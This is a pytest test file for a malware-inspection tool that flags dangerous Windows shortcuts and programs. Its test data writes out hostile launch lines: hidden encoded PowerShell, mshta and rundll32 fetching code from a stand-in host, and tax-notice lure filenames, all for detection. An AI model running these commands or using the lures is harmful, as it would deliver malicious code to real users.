"""Shortcuts and programs read like a scan: what a .lnk would run, and what a Windows program really is.
The test files are built in memory (tests/binaries.py) and contain no working code."""

import io
import zipfile

import pytest

from agentxray import inspect_file
from agentxray.binary import program_facts, shortcut
from agentxray.server import advise
from binaries import lnk, pe

POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"


def ids(r):
    return {f["technique"]: f["severity"] for f in r.findings}


def advice(name, data):
    return " ".join(advise(inspect_file(name, data), "file")["advice"])


def zipped(members):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for name, data in members.items():
            z.writestr(name, data)
    return buf.getvalue()


@pytest.mark.parametrize("args, why", [
    (dict(target=POWERSHELL, arguments="-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA="), "encoded"),
    (dict(relative=r"..\..\Windows\System32\mshta.exe", arguments="https://x.example/a.hta"), "remote"),
    (dict(target=r"C:\Windows\System32\cmd.exe", arguments="/c start notes.pdf"), "shell"),
    (dict(target=r"C:\Windows\System32\rundll32.exe", arguments=r"\\x.example@80\share\a.dll,Run"), "remote"),
    (dict(target=r"C:\Windows\explorer.exe", arguments="notes" + " " * 300 + "x"), "padded"),
])
def test_a_shortcut_says_what_it_runs(args, why):
    r = inspect_file("稅務通知.pdf.lnk", lnk(**args))
    assert r.verdict == "quarantine" and ids(r)[f"shortcut_{why}"] == "high"
    assert (args.get("target") or args["relative"]).split("\\")[-1] in advice("稅務通知.pdf.lnk", lnk(**args))


def test_a_shortcut_inside_a_zip_says_what_it_runs():
    data = zipped({"通知.pdf.lnk": lnk(target=POWERSHELL, arguments="-enc " + "A" * 40), "readme.txt": b"hi"})
    r = inspect_file("2027年最新稅務審查通告，請電腦查閱.zip", data)
    assert "shortcut_encoded" in ids(r) and "open_on_computer" in ids(r)


def test_a_shortcut_with_a_document_icon_and_hidden_window():
    data = lnk(target=POWERSHELL, arguments="-enc " + "A" * 40, icon=r"C:\Program Files\Adobe\Acrobat.exe",
               minimized=True)
    assert {"shortcut_icon", "shortcut_hidden"} <= set(ids(inspect_file("invoice.lnk", data)))


def test_a_plain_shortcut_names_its_target_only():
    r = inspect_file("Report.lnk", lnk(target=r"C:\Users\me\Documents\Report.docx"))
    assert ids(r).get("shortcut_target") == "low" and not any(t.startswith("shortcut_e") for t in ids(r))


def test_a_shortcut_by_its_bytes_under_another_name():
    assert "shortcut_shell" in ids(inspect_file("invoice.pdf", lnk(target=r"C:\Windows\System32\cmd.exe",
                                                                     arguments="/c whoami")))


def test_broken_shortcuts_dont_crash():
    for n in range(0, 200, 7):
        shortcut(lnk(target=POWERSHELL, arguments="-enc AAAA")[:n])
    assert shortcut(b"not a shortcut") is None


@pytest.mark.parametrize("product", ["AnyDesk", "TeamViewer", "ToDesk", "向日葵"])
def test_remote_control_software_under_another_name(product):
    data = pe(version={"OriginalFilename": f"{product}.exe", "ProductName": product})
    r = inspect_file("2027年稅務審查通告.exe", data)
    assert ids(r)["remote_control"] == "high" and product in advice("2027年稅務審查通告.exe", data)


def test_what_a_program_asks_for():
    data = pe(imports=[("kernel32.dll", "VirtualAllocEx"), ("kernel32.dll", "WriteProcessMemory"),
                       ("urlmon.dll", "URLDownloadToFileW"), ("user32.dll", "SetWindowsHookExW")],
              section_names=("UPX0", "UPX1", ".rsrc"), version={"OriginalFilename": "svc.exe"})
    found = ids(inspect_file("invoice.exe", data))
    assert {"injects", "downloads", "keylogger", "packed", "renamed"} <= set(found)
    assert found["runs_code"] == "high"


def test_an_ordinary_program_gets_no_extra_reasons():
    data = pe(imports=[("user32.dll", "MessageBoxW"), ("kernel32.dll", "CreateFileW")],
              version={"OriginalFilename": "setup.exe"}, signed=True)
    assert set(ids(inspect_file("setup.exe", data))) == {"runs_code"}


def test_a_32_bit_program_and_a_program_inside_a_zip():
    data = pe(imports=[("urlmon.dll", "URLDownloadToFileA")], wide=False)
    assert program_facts(data)["imports"] == {"urldownloadtofilea"}
    assert "downloads" in ids(inspect_file("files.zip", zipped({"invoice.pdf.exe": data})))


def test_broken_programs_dont_crash():
    data = pe(imports=[("urlmon.dll", "URLDownloadToFileA")], version={"ProductName": "AnyDesk"})
    for n in range(0, len(data), 97):
        inspect_file("a.exe", data[:n])
    assert program_facts(b"MZ" + b"\xff" * 200) is None
